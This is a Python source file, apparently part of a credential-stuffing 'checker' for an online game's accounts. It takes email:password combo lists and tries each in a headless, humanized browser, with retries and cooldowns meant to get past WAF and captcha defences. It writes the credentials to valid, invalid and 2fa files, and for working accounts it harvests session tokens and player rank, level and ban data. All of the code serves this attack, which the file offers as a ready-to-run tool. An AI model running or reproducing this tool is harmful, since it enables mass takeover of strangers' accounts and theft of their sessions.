                await _safe_close(ctx)
                ctx, page, _ = await _build_context_and_page(browser)
                batch_count = 0
                async with ui_lock:
                    dashboard.bump("ctx_reset")

            status, data = "error", {}
            for cycle in range(MAX_LOGIN_CYCLES):
                try:
                    status, data = await asyncio.wait_for(
                        do_login(page, ctx, email, password, variant=cycle),
                        timeout=DO_LOGIN_TIMEOUT,
                    )
                except asyncio.TimeoutError:
                    async with ui_lock:
                        dashboard.bump("timeouts")
                    status, data = "retry", {"message": "do_login_hard_timeout"}

                if status in ("valid", "2fa", "invalid"):
                    break

                msg = str((data or {}).get("message", "")).lower()
                if "page_closed" in msg or "hard_timeout" in msg:
                    await _safe_close(page)
                    await _safe_close(ctx)
                    ctx, page, _ = await _build_context_and_page(browser)
                    async with ui_lock:
                        dashboard.bump("ctx_reset")
                else:
                    await reset_session(page, ctx)

                backoff = RETRY_PAUSE + random.uniform(0.05, 0.2) + cycle * 0.35
                await asyncio.sleep(backoff)

            batch_count += 1
            await retry_state.register_status(wid, status)

            if status == 'valid' and not (
                str((data or {}).get('guid') or '').strip()
                and str((data or {}).get('session') or '').strip()
            ):
                status, data = 'error', {'message': 'code_0_missing_session'}

            if status == 'valid':
                guid = str((data or {}).get('guid') or '')
                sess = str((data or {}).get('session') or '')
                role_id = str((data or {}).get('app_role_id') or '')
                async with ui_lock:
                    dashboard.add_activity("✦", "bold bright_green", email,
                                           "valid", "bright_green",
                                           extra="" if (guid and sess) else "no session")
                    dashboard.update_stats('valid')
                await info_q.put((email, password, guid, sess, role_id))
            elif status == 'invalid':
                async with ui_lock:
                    dashboard.add_activity("✗", "bold bright_red", email,
                                           "invalid", "bright_red")
                    dashboard.update_stats('invalid')
                with open(os.path.join(OUTPUT_DIR, 'invalid.txt'), 'a', encoding='utf-8') as f:
                    f.write(f"{email}:{password}\n")
            elif status == '2fa':
                async with ui_lock:
                    dashboard.add_activity("◈", "bold magenta", email,
                                           "2fa", "magenta")
                    dashboard.update_stats('2fa')
                with open(os.path.join(OUTPUT_DIR, '2fa.txt'), 'a', encoding='utf-8') as f:
                    f.write(f"{email}:{password}\n")
            else:
                msg = str((data or {}).get('message', '?'))[:60]
                label = "waf" if status in ('retry', 'waf') else "error"
                async with ui_lock:
                    dashboard.add_activity("⚠" if label == "waf" else "✱",
                                           "bold yellow" if label == "waf" else "yellow",
                                           email, label,
                                           "bright_yellow" if label == "waf" else "yellow",
                                           extra=msg)
                    dashboard.update_stats(label)
                with open(os.path.join(OUTPUT_DIR, 'errors.txt'), 'a', encoding='utf-8') as f:
                    f.write(f"{email}:{password} | {msg}\n")

                cd = await retry_state.maybe_worker_cooldown(wid)
                if cd > 0:
                    async with ui_lock:
                        dashboard.bump("cooldown")
                        dashboard.add_activity(
                            "＝", "bold bright_yellow", f"worker {wid}",
                            "cooldown", "bright_yellow",
                            extra=f"{cd:.1f}s",
                        )
                gd = await retry_state.maybe_global_cooldown()
                if gd > 0:
                    async with ui_lock:
                        dashboard.bump("cooldown")
                        dashboard.add_activity(
                            "＝", "bold bright_yellow", "ALL",
                            "GLOBAL", "bright_yellow",
                            extra=f"{gd:.1f}s (WAF spike)",
                        )

            await asyncio.sleep(random.uniform(0.25, 0.6))
    except Exception as e:
        # A worker dying must not eat the combo it was holding.
        if email is not None and email not in requeued:
            requeued.add(email)
            try:
                combo_q.put_nowait((email, password))
            except Exception:
                pass
        async with ui_lock:
            dashboard.add_log(f"worker {wid} err: {str(e)[:40]}", "red")
        await asyncio.sleep(1.0)
    finally:
        await _safe_close(page)
        await _safe_close(ctx)
        active_login_workers[0] -= 1


async def info_worker(wid, info_q, combo_q, dashboard, executor, dm,
                      active_login_workers, ui_lock):
    while True:
        try:
            email, password, guid, sess, role_id = info_q.get_nowait()
        except asyncio.QueueEmpty:
            if (active_login_workers[0] == 0 and combo_q.empty() and info_q.empty()):
                break
            await asyncio.sleep(0.5)
            continue

        async with ui_lock:
            dashboard.add_activity("…", "bold cyan", email,
                                   "fetch", "cyan", extra="pulling player info")

        info = await fetch_info_async(guid, sess, dm, role_id=role_id, executor=executor)

        if info:
            d = info.get('data', {})
            bi = d.get('basic_info', {})
            gi = d.get('game_info', {})
            is_banned, ban_reason = _extract_ban_status(info)
            rank_raw = gi.get('current_rank') or 'Unknown'
            rank_key = _short_rank(rank_raw)
            async with ui_lock:
                dashboard.add_hit(
                    email, info.get('role_id', '?'),
                    bi.get('level', '?'), rank_raw,
                    zone_id=info.get('zone_id'),
                    banned=is_banned,
                )
                dashboard.rank_counts[rank_key] += 1
                if is_banned:
                    dashboard.banned += 1
                    dashboard.bump("banned")
                    if (info.get('ban_info') or {}).get('ban_code'):
                        dashboard.bump("ban_code")
                    dashboard.add_activity(
                        "⊘", "bold bright_red", email, "banned", "bright_red",
                        extra=ban_reason,
                    )
                else:
                    dashboard.add_activity(
                        "✦", "bold bright_green", email, "saved", "bright_green",
                        extra=f"{rank_raw} Lv{bi.get('level', '?')}",
                    )
            save_msg = save_result_files(email, password, guid, sess, info)
            async with ui_lock:
                if "SAVED" not in save_msg:
                    dashboard.add_log(save_msg, "red")
        else:
            async with ui_lock:
                dashboard.add_activity("✗", "bold yellow", email,
                                       "no info", "yellow")
            save_result_files(email, password, guid, sess, None)


# ═══════════════════════════════════════════════════════════════════
#  RECHECK HELPERS
# ═══════════════════════════════════════════════════════════════════

def load_error_combos():
    seen = set()
    out = []
    sources = [
        os.path.join(OUTPUT_DIR, 'errors.txt'),
        os.path.join(_HERE, 'errors.txt'),
    ]
    for path in sources:
        if not os.path.exists(path):
            continue
        with open(path, 'r', encoding='utf-8', errors='ignore') as f:
            for ln in f:
                line = ln.strip()
                if not line or line.startswith("Login: "):
                    continue
                line = line.split(' | ', 1)[0]
                if ':' not in line:
                    continue
                a, b = line.split(':', 1)
                a, b = a.strip(), b.strip()
                if a and b and a not in seen:
                    seen.add(a)
                    out.append((a, b))
    return out


def archive_errors_file():
    src = os.path.join(OUTPUT_DIR, 'errors.txt')
    if os.path.exists(src):
        ts = dt.now().strftime('%Y%m%d_%H%M%S')
        dst = os.path.join(OUTPUT_DIR, f'errors_{ts}.txt')
        try:
            os.replace(src, dst)
        except Exception:
            pass


async def run_pass(pass_idx, combos, dashboard, browser, executor, dm,
                   retry_state, attempt_map, max_attempts, ui_lock,
                   total_passes=1):
    combo_q = asyncio.Queue()
    info_q = asyncio.Queue()
    for c in combos:
        combo_q.put_nowait(c)

    active_login_workers = [NUM_CONTEXTS]
    dashboard.set_pass(pass_idx + 1, total_passes)

    tasks = []
    for i in range(NUM_CONTEXTS):
        tasks.append(asyncio.create_task(
            login_worker(i, combo_q, info_q, browser, dashboard,
                         active_login_workers, ui_lock, retry_state,
                         attempt_map, max_attempts)
        ))
    for i in range(INFO_WORKERS):
        tasks.append(asyncio.create_task(
            info_worker(i, info_q, combo_q, dashboard, executor, dm,
                        active_login_workers, ui_lock)
        ))

    await asyncio.gather(*tasks, return_exceptions=True)

    # Nothing may vanish silently: anything still queued is written back to
    # errors.txt so the recheck pass retries it.
    leftover = []
    while True:
        try:
            leftover.append(combo_q.get_nowait())
        except asyncio.QueueEmpty:
            break
    while True:
        try:
            em, pw, _g, _s, _r = info_q.get_nowait()
        except asyncio.QueueEmpty:
            break
        leftover.append((em, pw))
    if leftover:
        try:
            with open(os.path.join(OUTPUT_DIR, 'errors.txt'), 'a', encoding='utf-8') as f:
                for em, pw in leftover:
                    f.write(f"{em}:{pw}\n")
        except Exception:
            pass
        dashboard.add_log(
            f"pass {pass_idx}: {len(leftover)} unprocessed combos queued for recheck",
            "yellow",
        )

    return dashboard


# ═══════════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════════

async def main():
    global HEADLESS, NUM_CONTEXTS, MAX_RECHECK_PASSES
    os.system("cls" if os.name == "nt" else "clear")

    _b = Text()
    _b.append("━" * 58 + "\n", style="bright_magenta")
    _b.append("━━ .✦··········· ", style="magenta")
    _b.append("· " * 30, style="bright_black")
    _b.append(" ···········✦. ━━\n", style="magenta")
    _b.append("\n", style="")
    _b.append("      ╭" + "─" * 14 + "╮\n", style="bright_cyan")
    _b.append("      │  ", style="bright_cyan")
    _b.append(_sc("LEGIThea"), style="bold bright_magenta")
    _b.append("  │\n", style="bright_cyan")
    _b.append("      ╰" + "─" * 14 + "╯\n", style="bright_cyan")
    _b.append("\n", style="")
    _b.append("   ◈ ", style="bright_yellow")
    _b.append(_sc("UPASS CHECKER"), style="bold bright_cyan")
    _b.append("  ·  ", style="bright_black")
    _b.append(_sc("FULL MODE"), style="bold bright_magenta")
    _b.append("  ·  ", style="bright_black")
    _b.append(_sc("V1.8"), style="bold bright_green")
    _b.append("\n\n", style="")
    _b.append("━━ .✦··········· ", style="magenta")
    _b.append("· " * 30, style="bright_black")
    _b.append(" ···········✦. ━━\n", style="magenta")
    _b.append("━" * 58, style="bright_magenta")
    _CONSOLE.print(Panel(
        Align.center(_b),
        border_style="bright_magenta",
        box=_rbox.DOUBLE_EDGE,
        padding=(1, 3),
    ))
    _CONSOLE.print()

    combo_path = _CONSOLE.input(
        f"[bright_yellow]{_sc('combo file')}[/] [dim][combo.txt][/]: "
    ).strip() or "combo.txt"
    if not os.path.exists(combo_path):
        _CONSOLE.print(f"[bright_red][!] file not found: {combo_path}[/]")
        return

    try:
        NUM_CONTEXTS = int(_CONSOLE.input(
            f"[bright_yellow]{_sc('contexts')} (1-10)[/] [dim][3][/]: "
        ).strip() or 3)
        NUM_CONTEXTS = max(1, min(NUM_CONTEXTS, 10))
    except ValueError:
        NUM_CONTEXTS = 3

    HEADLESS = (_CONSOLE.input(
        f"[bright_yellow]{_sc('headless')} (y/n)[/] [dim][y][/]: "
    ).strip().lower() or 'y') == 'y'

    try:
        MAX_RECHECK_PASSES = int(_CONSOLE.input(
            f"[bright_yellow]{_sc('recheck passes')} (0-5)[/] [dim][2][/]: "
        ).strip() or 2)
        MAX_RECHECK_PASSES = max(0, min(MAX_RECHECK_PASSES, 5))
    except ValueError:
        MAX_RECHECK_PASSES = 2

    _conf = Table.grid(padding=(0, 2))
    _conf.add_column(justify="right")
    _conf.add_column()
    _conf.add_column(justify="left")
    _conf.add_row(_badge("C", "bright_cyan"), _sc("contexts"), f"[bold white]{NUM_CONTEXTS}[/]")
    _conf.add_row(_badge("I", "bright_yellow"), _sc("info workers"), f"[bold white]{INFO_WORKERS}[/]")
    _conf.add_row(_badge("H", "bright_magenta"), _sc("headless"),
                  "[bold bright_green]● ON[/]" if HEADLESS else "[bold bright_red]● OFF[/]")
    _conf.add_row(_badge("R", "bright_green"), _sc("recheck passes"),
                  f"[bold white]{MAX_RECHECK_PASSES}[/]")
    _conf.add_row(_badge("T", "bright_blue"), _sc("retry mode"),
                  "[bold bright_green]● CAPPED[/]")
    _CONSOLE.print(Panel(
        _conf, title=_panel_title("config", "config", "cyan"),
        border_style="bright_cyan", box=_rbox.ROUNDED, padding=(0, 2),
    ))
    _CONSOLE.print()

    done_emails = set()
    for fname in ['valid.txt', 'banned.txt', 'invalid.txt', '2fa.txt']:
        fpath = os.path.join(OUTPUT_DIR, fname)
        if os.path.exists(fpath):
            with open(fpath, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    if line.startswith("Login: "):
                        val = line.split("Login: ", 1)[1].strip()
                        if ':' in val:
                            done_emails.add(val.split(':', 1)[0].strip())
                    elif ':' in line and not line.startswith(" "):
                        done_emails.add(line.split(':', 1)[0].strip())

    initial_combos = []
    skipped = 0
    with open(combo_path, 'r', encoding='utf-8', errors='ignore') as f:
        for ln in f:
            if ':' in ln:
                a, b = ln.strip().split(':', 1)
                a, b = a.strip(), b.strip()
                if a and b and a not in done_emails:
                    initial_combos.append((a, b))
                else:
                    skipped += 1

    _CONSOLE.print(f"[green][*] {_sc('loaded')} {len(initial_combos)} {_sc('combos')}.[/]")
    if skipped:
        _CONSOLE.print(f"[yellow][*] {_sc('skipped')} {skipped} {_sc('already checked')}.[/]")
    if not initial_combos and MAX_RECHECK_PASSES == 0:
        _CONSOLE.print(f"[yellow][!] {_sc('nothing to check. exiting.')}[/]")
        return

    dm = DeviceManager(os.path.join(_HERE, 'devices.txt'))

    _CONSOLE.print(f"[green][*] {_sc('initializing browser...')}[/]")
    try:
        browser = await launch_async(headless=HEADLESS, humanize=True)
    except Exception as e:
        _CONSOLE.print(f"[red][!] {_sc('browser launch failed')}: {e}[/]")
        return

    executor = concurrent.futures.ThreadPoolExecutor(max_workers=INFO_WORKERS)
    retry_state = RetryState()
    attempt_map = defaultdict(int)
    max_attempts = 1 + MAX_RECHECK_PASSES
    ui_lock = asyncio.Lock()

    dashboard = LiveDashboard(len(initial_combos))
    dashboard.add_log("engine started", "bold cyan")

    all_passes = []
    current_combos = initial_combos
    total_passes = 1 + MAX_RECHECK_PASSES

    with Live(dashboard.render(), refresh_per_second=8, screen=True,
              vertical_overflow="visible") as live:
        if current_combos:
            for c in current_combos:
                attempt_map[c[0]] = 1
            all_passes.append((0, len(current_combos)))

            async def runner():
                await run_pass(
                    0, current_combos, dashboard, browser, executor, dm,
                    retry_state, attempt_map, max_attempts, ui_lock,
                    total_passes=total_passes,
                )

            task = asyncio.create_task(runner())
            while not task.done():
                live.update(dashboard.render())
                await asyncio.sleep(0.15)
            await task
            live.update(dashboard.render())

        for p in range(1, MAX_RECHECK_PASSES + 1):
            err_combos = load_error_combos()
            done_emails_updated = set()
            for fname in ['valid.txt', 'banned.txt', 'invalid.txt', '2fa.txt']:
                fpath = os.path.join(OUTPUT_DIR, fname)
                if os.path.exists(fpath):
                    with open(fpath, 'r', encoding='utf-8', errors='ignore') as f:
                        for line in f:
                            if line.startswith("Login: "):
                                val = line.split("Login: ", 1)[1].strip()
                                if ':' in val:
                                    done_emails_updated.add(val.split(':', 1)[0].strip())
            err_combos = [
                (e, pw) for e, pw in err_combos
                if e not in done_emails_updated
                and attempt_map.get(e, 0) < max_attempts
            ]

            if not err_combos:
                dashboard.add_log(f"recheck pass {p}: no eligible errors", "cyan")
                break

            delay = RECHECK_BASE_DELAY * (2 ** (p - 1))
            dashboard.add_log(
                f"recheck pass {p}: {len(err_combos)} errors, waiting {delay:.0f}s",
                "bold yellow",
            )
            live.update(dashboard.render())
            await asyncio.sleep(delay)

            archive_errors_file()

            for e, pw in err_combos:
                attempt_map[e] = attempt_map.get(e, 1) + 1

            all_passes.append((p, len(err_combos)))
            dashboard.total += len(err_combos)

            async def runner2(combos=err_combos, pass_idx=p):
                await run_pass(
                    pass_idx, combos, dashboard, browser, executor, dm,
                    retry_state, attempt_map, max_attempts, ui_lock,
                    total_passes=total_passes,
                )

            task = asyncio.create_task(runner2())
            while not task.done():
                live.update(dashboard.render())
                await asyncio.sleep(0.15)
            await task
            live.update(dashboard.render())

    await _safe_close(browser)
    executor.shutdown(wait=False)

    _CONSOLE.print()
    _CONSOLE.print("[bright_magenta]━━ .✦" + "·" * 50 + "✦. ━━[/]")

    summary = Table(
        title=f"[bold bright_magenta]━━ .✦[/] [bright_cyan]◈[/] [bold bright_cyan]{_sc('scan summary')}[/] [bold bright_magenta]━━[/]",
        box=_rbox.DOUBLE_EDGE, show_header=True, header_style="bold bright_cyan",
        border_style="bright_magenta",
    )
    summary.add_column(_sc("result"), style="bold")
    summary.add_column(_sc("count"), justify="right")
    summary.add_row(
        f"[bright_green]✦[/] [bright_green]{_sc('valid')}[/]",
        f"[bold bright_green]{dashboard.valid}[/]",
    )
    summary.add_row(
        f"[bright_red]⊘[/] [bright_red]{_sc('banned')}[/]",
        f"[bold bright_red]{dashboard.banned}[/]",
    )
    summary.add_row(
        f"[magenta]◈[/] [magenta]{_sc('2fa')}[/]",
        f"[bold magenta]{dashboard.twofa}[/]",
    )
    summary.add_row(
        f"[bright_red]✗[/] [bright_red]{_sc('invalid')}[/]",
        f"[bold bright_red]{dashboard.invalid}[/]",
    )
    summary.add_row(
        f"[yellow]⚠[/] [yellow]{_sc('error')}[/]",
        f"[bold yellow]{dashboard.error + dashboard.waf}[/]",
    )
    summary.add_row(
        f"[bold]Σ[/] [bold]{_sc('total')}[/]",
        f"[bold]{dashboard.checked}[/]",
    )
    _CONSOLE.print(summary)

    det_tbl = Table(
        title=f"[bold bright_magenta]━━ .✦[/] [bright_yellow]◉[/] [bold bright_magenta]{_sc('detects summary')}[/] [bold bright_magenta]━━[/]",
        box=_rbox.DOUBLE_EDGE, show_header=True, header_style="bold bright_magenta",
        border_style="bright_magenta",
    )
    det_tbl.add_column(_sc("metric"))
    det_tbl.add_column(_sc("count"), justify="right")
    for k in ("waf_html", "captcha", "captcha_fail", "proxy_rot",
              "ctx_reset", "banned", "ban_code", "timeouts",
              "cooldown", "recheck"):
        det_tbl.add_row(_sc(k.replace("_", " ")), str(dashboard.health.get(k, 0)))
    _CONSOLE.print(det_tbl)

    _CONSOLE.print()
    _CONSOLE.print(f"[bold bright_green][+] {_sc('finished. check output folder.')}[/]")
    total_pass_str = " + ".join(f"pass{p}={n}" for p, n in all_passes) or "none"
    _CONSOLE.print(f"[dim]   {_sc('passes')}: {total_pass_str}[/]")
    _CONSOLE.print(
        f"[green]   {_sc('valid')}: {dashboard.valid}  |  "
        f"{_sc('banned')}: {dashboard.banned}  |  "
        f"{_sc('2fa')}: {dashboard.twofa}  |  "
        f"{_sc('invalid')}: {dashboard.invalid}  |  "
        f"{_sc('errors')}: {dashboard.error + dashboard.waf}[/]"
    )
    _CONSOLE.print("[bright_magenta]━━ .✦" + "·" * 50 + "✦. ━━[/]")


if __name__ == '__main__':
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[-] Stopped by user.")
